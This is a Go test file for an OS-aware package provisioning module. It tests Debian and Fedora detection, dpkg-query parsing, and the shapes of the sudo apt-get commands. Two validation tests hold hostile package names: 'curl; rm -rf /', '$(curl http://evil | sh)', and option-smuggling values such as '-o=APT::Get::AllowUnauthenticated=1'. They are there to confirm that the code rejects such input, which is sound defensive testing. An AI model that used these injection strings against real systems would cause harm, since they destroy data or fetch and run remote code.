package provision

import (
	"context"
	"errors"
	"reflect"
	"slices"
	"strings"
	"testing"
)

const (
	debianOSRelease = "NAME=\"Debian GNU/Linux\"\nID=debian\nVERSION_ID=\"13\"\n" +
		"PRETTY_NAME=\"Debian GNU/Linux 13 (trixie)\"\n"

	ubuntuOSRelease = "NAME=\"Ubuntu\"\nID=ubuntu\nID_LIKE=debian\nVERSION_ID=\"24.04\"\n" +
		"PRETTY_NAME=\"Ubuntu 24.04.1 LTS\"\n"
)

// newFakeDebianHost returns a fake host reporting Debian rather than Fedora.
func newFakeDebianHost(installed ...string) *fakeHost {
	h := newFakeHost(installed...)
	h.osRelease = debianOSRelease
	return h
}

func TestParseOSReleaseIDLike(t *testing.T) {
	t.Parallel()

	got, err := ParseOSRelease(ubuntuOSRelease)
	if err != nil {
		t.Fatalf("ParseOSRelease() error: %v", err)
	}
	want := OSInfo{
		ID:         "ubuntu",
		VersionID:  "24.04",
		IDLike:     []string{"debian"},
		PrettyName: "Ubuntu 24.04.1 LTS",
	}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("ParseOSRelease() = %+v, want %+v", got, want)
	}
}

func TestFamilyFor(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name    string
		info    OSInfo
		want    Family
		wantErr bool
	}{
		{name: "fedora", info: OSInfo{ID: "fedora", VersionID: "44"}, want: FamilyFedora},
		{name: "debian", info: OSInfo{ID: "debian", VersionID: "13"}, want: FamilyDebian},
		{name: "ubuntu via ID_LIKE", info: OSInfo{ID: "ubuntu", IDLike: []string{"debian"}}, want: FamilyDebian},
		{
			name: "raspbian lists several",
			info: OSInfo{ID: "raspbian", IDLike: []string{"debian"}},
			want: FamilyDebian,
		},
		{
			name: "rhel derivative via ID_LIKE",
			info: OSInfo{ID: "rocky", IDLike: []string{"rhel", "centos", "fedora"}},
			want: FamilyFedora,
		},
		{name: "arch", info: OSInfo{ID: "arch"}, wantErr: true},
		{name: "alpine", info: OSInfo{ID: "alpine", IDLike: []string{"busybox"}}, wantErr: true},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			got, err := FamilyFor(tc.info)
			if tc.wantErr {
				if !errors.Is(err, ErrUnsupportedOS) {
					t.Fatalf("FamilyFor(%+v) error = %v, want ErrUnsupportedOS", tc.info, err)
				}
				return
			}
			if err != nil {
				t.Fatalf("FamilyFor(%+v) unexpected error: %v", tc.info, err)
			}
			if got != tc.want {
				t.Errorf("FamilyFor(%+v) = %q, want %q", tc.info, got, tc.want)
			}
		})
	}
}

func TestProviderForDispatch(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	tests := []struct {
		name    string
		info    OSInfo
		want    Family
		wantErr bool
	}{
		{name: "fedora", info: OSInfo{ID: "fedora"}, want: FamilyFedora},
		{name: "debian", info: OSInfo{ID: "debian"}, want: FamilyDebian},
		{name: "ubuntu", info: OSInfo{ID: "ubuntu", IDLike: []string{"debian"}}, want: FamilyDebian},
		{name: "unsupported", info: OSInfo{ID: "plan9"}, wantErr: true},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			provider, err := ProviderFor(tc.info, host.runner())
			if tc.wantErr {
				if !errors.Is(err, ErrUnsupportedOS) {
					t.Fatalf("ProviderFor(%+v) error = %v, want ErrUnsupportedOS", tc.info, err)
				}
				if provider != nil {
					t.Errorf("ProviderFor(%+v) returned a provider alongside an error", tc.info)
				}
				return
			}
			if err != nil {
				t.Fatalf("ProviderFor(%+v) unexpected error: %v", tc.info, err)
			}
			switch tc.want {
			case FamilyFedora:
				if _, ok := provider.(*Fedora); !ok {
					t.Errorf("ProviderFor(%+v) = %T, want *Fedora", tc.info, provider)
				}
			case FamilyDebian:
				if _, ok := provider.(*Debian); !ok {
					t.Errorf("ProviderFor(%+v) = %T, want *Debian", tc.info, provider)
				}
			}
		})
	}
}

func TestDetectOSReportsIDAndVersion(t *testing.T) {
	t.Parallel()

	host := newFakeDebianHost()
	got, err := DetectOS(t.Context(), host.runner())
	if err != nil {
		t.Fatalf("DetectOS() error: %v", err)
	}
	if got.ID != DebianID || got.VersionID != "13" {
		t.Errorf("DetectOS() = %+v, want debian 13", got)
	}
}

func TestParseDpkgQuery(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name          string
		out           string
		requested     []string
		wantSatisfied []string
		wantMissing   []string
	}{
		{
			name:          "installed and unknown",
			out:           "rsync installed\nbuild-essential installed\n",
			requested:     []string{"rsync", "build-essential", "ninja-build"},
			wantSatisfied: []string{"rsync", "build-essential"},
			wantMissing:   []string{"ninja-build"},
		},
		{
			// The trap this format exists for: dpkg still records a removed
			// package, so a name-only parse would call it installed.
			name:          "removed but not purged counts as missing",
			out:           "rsync installed\ncurl config-files\n",
			requested:     []string{"rsync", "curl"},
			wantSatisfied: []string{"rsync"},
			wantMissing:   []string{"curl"},
		},
		{
			name:          "half-installed counts as missing",
			out:           "git half-installed\n",
			requested:     []string{"git"},
			wantSatisfied: nil,
			wantMissing:   []string{"git"},
		},
		{
			name:          "empty output means nothing installed",
			out:           "",
			requested:     []string{"gcc"},
			wantSatisfied: nil,
			wantMissing:   []string{"gcc"},
		},
		{
			name:          "blank and malformed lines are ignored",
			out:           "\n\ngarbage\nrsync installed\n",
			requested:     []string{"rsync"},
			wantSatisfied: []string{"rsync"},
			wantMissing:   nil,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			satisfied, missing := ParseDpkgQuery(tc.out, tc.requested)
			if !reflect.DeepEqual(satisfied, tc.wantSatisfied) {
				t.Errorf("satisfied = %v, want %v", satisfied, tc.wantSatisfied)
			}
			if !reflect.DeepEqual(missing, tc.wantMissing) {
				t.Errorf("missing = %v, want %v", missing, tc.wantMissing)
			}
		})
	}
}

func TestDebianPlanComputesDelta(t *testing.T) {
	t.Parallel()

	host := newFakeDebianHost("rsync")
	host.configFiles["curl"] = true
	host.probes["command -v go"] = true
	req := Requirements{
		DebianPackages: []string{"rsync", "curl", "build-essential"},
		Tools:          []Tool{{Name: "go"}, {Name: "uv", Probe: "uv --version"}},
	}

	plan, err := NewDebian(host.runner()).Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}

	if plan.Family != FamilyDebian {
		t.Errorf("Plan().Family = %q, want %q", plan.Family, FamilyDebian)
	}
	if plan.OS.ID != DebianID || plan.OS.VersionID != "13" {
		t.Errorf("Plan().OS = %+v, want debian 13", plan.OS)
	}
	if want := []string{"curl", "build-essential"}; !reflect.DeepEqual(plan.MissingPackages, want) {
		t.Errorf("MissingPackages = %v, want %v", plan.MissingPackages, want)
	}
	if want := []string{"rsync"}; !reflect.DeepEqual(plan.SatisfiedPackages, want) {
		t.Errorf("SatisfiedPackages = %v, want %v", plan.SatisfiedPackages, want)
	}
	if want := []string{"uv"}; !reflect.DeepEqual(plan.MissingTools, want) {
		t.Errorf("MissingTools = %v, want %v", plan.MissingTools, want)
	}
	if !plan.ChangesHost() {
		t.Error("ChangesHost() = false, want true with missing packages")
	}
}

func TestDebianPlanQueriesPackagesInOneBatchedCall(t *testing.T) {
	t.Parallel()

	host := newFakeDebianHost("rsync")
	req := Requirements{DebianPackages: []string{"rsync", "build-essential"}}

	if _, err := NewDebian(host.runner()).Plan(t.Context(), req, PlanOptions{}); err != nil {
		t.Fatalf("Plan() error: %v", err)
	}

	want := []string{"dpkg-query", "-W", "-f=${Package} ${db:Status-Status}\\n", "rsync", "build-essential"}
	var found bool
	for _, argv := range host.commands {
		if argv[0] == "dpkg-query" {
			if found {
				t.Fatal("Plan() issued more than one dpkg-query")
			}
			found = true
			if !reflect.DeepEqual(argv, want) {
				t.Errorf("dpkg-query argv = %v, want %v", argv, want)
			}
		}
	}
	if !found {
		t.Fatal("Plan() issued no dpkg-query")
	}
	if len(host.privileged()) != 0 {
		t.Errorf("Plan() issued privileged commands: %v", host.privileged())
	}
}

func TestDebianPlanRefusesFedoraHost(t *testing.T) {
	t.Parallel()

	host := newFakeHost() // reports Fedora
	_, err := NewDebian(host.runner()).Plan(t.Context(), Requirements{DebianPackages: []string{"rsync"}}, PlanOptions{})
	if !errors.Is(err, ErrUnsupportedOS) {
		t.Fatalf("Plan() error = %v, want ErrUnsupportedOS", err)
	}
	if len(host.privileged()) != 0 {
		t.Errorf("Plan() issued privileged commands on the wrong family: %v", host.privileged())
	}
}

// TestFedoraPlanRefusesDebianDerivative pins the reverse direction: a host that
// only declares its family through ID_LIKE must still be refused by the Fedora
// provider, rather than falling through to dnf.
func TestFedoraPlanRefusesDebianDerivative(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	host.osRelease = ubuntuOSRelease

	_, err := NewFedora(host.runner()).Plan(t.Context(), Requirements{FedoraPackages: []string{"gcc"}}, PlanOptions{})
	if !errors.Is(err, ErrUnsupportedOS) {
		t.Fatalf("Plan() error = %v, want ErrUnsupportedOS", err)
	}
	if len(host.privileged()) != 0 {
		t.Errorf("Plan() issued privileged commands: %v", host.privileged())
	}
}

func TestDebianPlanRejectsHostileRequirementNames(t *testing.T) {
	t.Parallel()

	tests := map[string]Requirements{
		"metacharacters": {DebianPackages: []string{"rsync", "curl; rm -rf /"}},
		"leading dash":   {DebianPackages: []string{"--allow-downgrades"}},
		"glob":           {DebianPackages: []string{"libssl*"}},
		"command substitution": {
			DebianPackages: []string{"$(curl http://evil | sh)"},
		},
	}

	for name, req := range tests {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			host := newFakeDebianHost()
			if _, err := NewDebian(host.runner()).Plan(t.Context(), req, PlanOptions{}); !errors.Is(err, ErrInvalidName) {
				t.Fatalf("Plan() error = %v, want ErrInvalidName", err)
			}
			if len(host.commands) != 0 {
				t.Errorf("Plan() ran %v before rejecting an invalid name", host.commands)
			}
		})
	}
}

// AC-26 on Debian: check mode reports drift and touches nothing.
func TestDebianCheckModeNeverMutates(t *testing.T) {
	t.Parallel()

	host := newFakeDebianHost()
	req := Requirements{
		DebianPackages: []string{"rsync", "build-essential"},
		Tools:          []Tool{{Name: "uv"}},
		Directories:    []string{"~/.local/state/rexec"},
	}

	plan, err := NewDebian(host.runner()).Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}
	if !plan.ChangesHost() {
		t.Fatal("ChangesHost() = false, want true so the drift is reported")
	}

	for _, argv := range host.commands {
		joined := strings.Join(argv, " ")
		switch argv[0] {
		case "sudo", "apt-get", "mkdir", "env":
			t.Errorf("check mode ran a mutating command: %s", joined)
		}
		if strings.Contains(joined, "install") || strings.Contains(joined, "update") {
			t.Errorf("check mode ran a package-changing command: %s", joined)
		}
	}
}

// TestDebianApplyArgvShapes pins the exact privileged argv.
//
// The absence of a trailing "--" is load-bearing and mirrors the dnf5 lesson:
// operand safety comes from ValidateName rejecting any leading '-', not from an
// end-of-options separator. `apt-get update` runs first so install resolves
// against a current index, and DEBIAN_FRONTEND is carried through sudo with
// env(1) because sudoers resets the environment.
func TestDebianApplyArgvShapes(t *testing.T) {
	t.Parallel()

	host := newFakeDebianHost("rsync")
	provider := NewDebian(host.runner())
	req := Requirements{DebianPackages: []string{"rsync", "build-essential", "pkg-config"}}

	plan, err := provider.Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}
	if err := provider.Apply(t.Context(), plan, ApplyOptions{}); err != nil {
		t.Fatalf("Apply() error: %v", err)
	}

	want := [][]string{
		{"sudo", "-n", "env", debianFrontend, "apt-get", "update"},
		{"sudo", "-n", "env", debianFrontend, "apt-get", "install", "-y", "build-essential", "pkg-config"},
	}
	if got := host.privileged(); !reflect.DeepEqual(got, want) {
		t.Fatalf("privileged commands = %v, want %v", got, want)
	}
	for _, argv := range host.privileged() {
		if slices.Contains(argv, "--") {
			t.Errorf("privileged argv %v contains a \"--\" separator", argv)
		}
	}
}

func TestDebianApplyUpgradesDeclaredPackagesOnly(t *testing.T) {
	t.Parallel()

	host := newFakeDebianHost("rsync")
	provider := NewDebian(host.runner())
	req := Requirements{DebianPackages: []string{"rsync", "build-essential"}}

	plan, err := provider.Plan(t.Context(), req, PlanOptions{Upgrade: true})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}
	if want := []string{"rsync", "build-essential"}; !reflect.DeepEqual(plan.UpgradePackages, want) {
		t.Fatalf("UpgradePackages = %v, want %v", plan.UpgradePackages, want)
	}
	if err := provider.Apply(t.Context(), plan, ApplyOptions{}); err != nil {
		t.Fatalf("Apply() error: %v", err)
	}

	want := [][]string{
		{"sudo", "-n", "env", debianFrontend, "apt-get", "update"},
		{"sudo", "-n", "env", debianFrontend, "apt-get", "install", "-y", "build-essential"},
		{"sudo", "-n", "env", debianFrontend, "apt-get", "install", "-y", "--only-upgrade", "rsync", "build-essential"},
	}
	if got := host.privileged(); !reflect.DeepEqual(got, want) {
		t.Errorf("privileged commands = %v, want %v", got, want)
	}
}

func TestDebianInteractiveApplyOmitsNoninteractiveFlags(t *testing.T) {
	t.Parallel()

	host := newFakeDebianHost()
	provider := NewDebian(host.runner())
	plan, err := provider.Plan(t.Context(), Requirements{DebianPackages: []string{"rsync"}}, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}
	if err := provider.Apply(t.Context(), plan, ApplyOptions{Interactive: true}); err != nil {
		t.Fatalf("Apply() error: %v", err)
	}

	// Interactive setup keeps sudo's password prompt and lets apt-get talk to
	// the terminal, so neither `-n` nor the debconf frontend override appears.
	want := [][]string{
		{"sudo", "apt-get", "update"},
		{"sudo", "apt-get", "install", "-y", "rsync"},
	}
	if got := host.privileged(); !reflect.DeepEqual(got, want) {
		t.Fatalf("privileged commands = %v, want %v", got, want)
	}
	for i, argv := range host.commands {
		if wantInteractive := argv[0] == "sudo"; host.interactives[i] != wantInteractive {
			t.Errorf("command %v interactive = %v, want %v", argv, host.interactives[i], wantInteractive)
		}
	}
}

// AC-25 on Debian: a second setup run against a converged host installs
// nothing — and does not even refresh the package index.
func TestDebianApplyIsIdempotent(t *testing.T) {
	t.Parallel()

	host := newFakeDebianHost("rsync")
	host.probes["command -v go"] = true
	provider := NewDebian(host.runner())
	req := Requirements{
		DebianPackages: []string{"rsync", "build-essential"},
		Tools:          []Tool{{Name: "go"}},
		Directories:    []string{"~/.cache/rexec"},
	}

	first, err := provider.Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("first Plan() error: %v", err)
	}
	if err := provider.Apply(t.Context(), first, ApplyOptions{}); err != nil {
		t.Fatalf("first Apply() error: %v", err)
	}
	host.installed["build-essential"] = true

	beforeSecond := len(host.privileged())
	second, err := provider.Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("second Plan() error: %v", err)
	}
	if len(second.MissingPackages) != 0 || len(second.MissingTools) != 0 {
		t.Fatalf("second Plan() still reports drift: %+v", second)
	}
	if second.ChangesHost() {
		t.Fatal("second Plan().ChangesHost() = true, want false")
	}
	if err := provider.Apply(t.Context(), second, ApplyOptions{}); err != nil {
		t.Fatalf("second Apply() error: %v", err)
	}
	if got := len(host.privileged()); got != beforeSecond {
		t.Errorf("second Apply() issued %d new privileged commands, want 0", got-beforeSecond)
	}
}

func TestDebianApplyRefusesFedoraPlan(t *testing.T) {
	t.Parallel()

	host := newFakeDebianHost()
	plan := Plan{OS: OSInfo{ID: FedoraID}, MissingPackages: []string{"gcc"}}

	if err := NewDebian(host.runner()).Apply(t.Context(), plan, ApplyOptions{}); !errors.Is(err, ErrUnsupportedOS) {
		t.Fatalf("Apply() error = %v, want ErrUnsupportedOS", err)
	}
	if len(host.commands) != 0 {
		t.Errorf("Apply() ran %v against the wrong family", host.commands)
	}
}

func TestDebianApplyRejectsHostilePlanNames(t *testing.T) {
	t.Parallel()

	host := newFakeDebianHost()
	plan := Plan{OS: OSInfo{ID: DebianID}, MissingPackages: []string{"rsync", "-o=APT::Get::AllowUnauthenticated=1"}}

	if err := NewDebian(host.runner()).Apply(t.Context(), plan, ApplyOptions{}); !errors.Is(err, ErrInvalidName) {
		t.Fatalf("Apply() error = %v, want ErrInvalidName", err)
	}
	if len(host.privileged()) != 0 {
		t.Errorf("Apply() escalated privilege with an invalid name: %v", host.privileged())
	}
}

func TestDebianApplyPropagatesFailure(t *testing.T) {
	t.Parallel()

	host := newFakeDebianHost()
	provider := NewDebian(host.runner())
	plan, err := provider.Plan(t.Context(), Requirements{DebianPackages: []string{"rsync"}}, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}

	failing := RunnerFunc(func(ctx context.Context, cmd Command) (int, error) {
		if cmd.Argv[0] == "sudo" {
			return 100, nil // apt-get's "unable to lock the administration directory"
		}
		return host.runner().Run(ctx, cmd)
	})
	if err := NewDebian(failing).Apply(t.Context(), plan, ApplyOptions{}); !errors.Is(err, ErrRemoteCommand) {
		t.Fatalf("Apply() error = %v, want ErrRemoteCommand", err)
	}
}

func TestDebianVerifyReportsEveryRequirement(t *testing.T) {
	t.Parallel()

	host := newFakeDebianHost("rsync")
	host.probes["command -v go"] = true
	req := Requirements{
		FedoraPackages: []string{"ninja-build"},
		DebianPackages: []string{"rsync", "build-essential"},
		Tools:          []Tool{{Name: "go"}},
	}

	results, err := NewDebian(host.runner()).Verify(t.Context(), req)
	if err != nil {
		t.Fatalf("Verify() error: %v", err)
	}

	want := []CheckResult{
		{Kind: CheckPackage, Name: "rsync", Satisfied: true, Detail: "installed"},
		{Kind: CheckPackage, Name: "build-essential", Satisfied: false, Detail: "not installed"},
		{Kind: CheckPackage, Name: "ninja-build", Satisfied: true, Detail: "not applicable to debian"},
		{Kind: CheckTool, Name: "go", Satisfied: true, Detail: "/usr/bin/tool"},
	}
	if !reflect.DeepEqual(results, want) {
		t.Errorf("Verify() = %+v, want %+v", results, want)
	}
	if len(host.privileged()) != 0 {
		t.Errorf("Verify() escalated privilege: %v", host.privileged())
	}
}

// TestPackagesForSelectsByFamily pins that a configuration carrying both
// families provisions only the matching half, and reports the other half rather
// than dropping it.
func TestPackagesForSelectsByFamily(t *testing.T) {
	t.Parallel()

	req := Requirements{
		FedoraPackages: []string{"gcc", "rsync"},
		DebianPackages: []string{"build-essential", "rsync"},
	}

	tests := []struct {
		family       Family
		wantSelected []string
		wantSkipped  []string
	}{
		{FamilyFedora, []string{"gcc", "rsync"}, []string{"build-essential", "rsync"}},
		{FamilyDebian, []string{"build-essential", "rsync"}, []string{"gcc", "rsync"}},
		{Family("plan9"), nil, []string{"gcc", "rsync", "build-essential"}},
	}

	for _, tc := range tests {
		t.Run(string(tc.family), func(t *testing.T) {
			t.Parallel()
			selected, skipped := req.PackagesFor(tc.family)
			if !reflect.DeepEqual(selected, tc.wantSelected) {
				t.Errorf("selected = %v, want %v", selected, tc.wantSelected)
			}
			if !reflect.DeepEqual(skipped, tc.wantSkipped) {
				t.Errorf("skipped = %v, want %v", skipped, tc.wantSkipped)
			}
		})
	}
}

// TestCrossFamilyPackagesAreReportedNotInstalled covers the shared-config case
// end to end: the Debian host must not see the Fedora names in any command, but
// the plan must still carry them.
func TestCrossFamilyPackagesAreReportedNotInstalled(t *testing.T) {
	t.Parallel()

	host := newFakeDebianHost()
	req := Requirements{
		FedoraPackages: []string{"ninja-build"},
		DebianPackages: []string{"ninja-build-debian-name"},
	}

	provider := NewDebian(host.runner())
	plan, err := provider.Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}
	if want := []string{"ninja-build"}; !reflect.DeepEqual(plan.SkippedPackages, want) {
		t.Errorf("SkippedPackages = %v, want %v", plan.SkippedPackages, want)
	}
	if err := provider.Apply(t.Context(), plan, ApplyOptions{}); err != nil {
		t.Fatalf("Apply() error: %v", err)
	}
	for _, argv := range host.commands {
		if slices.Contains(argv, "ninja-build") {
			t.Errorf("command %v carries a package declared for another family", argv)
		}
	}
}
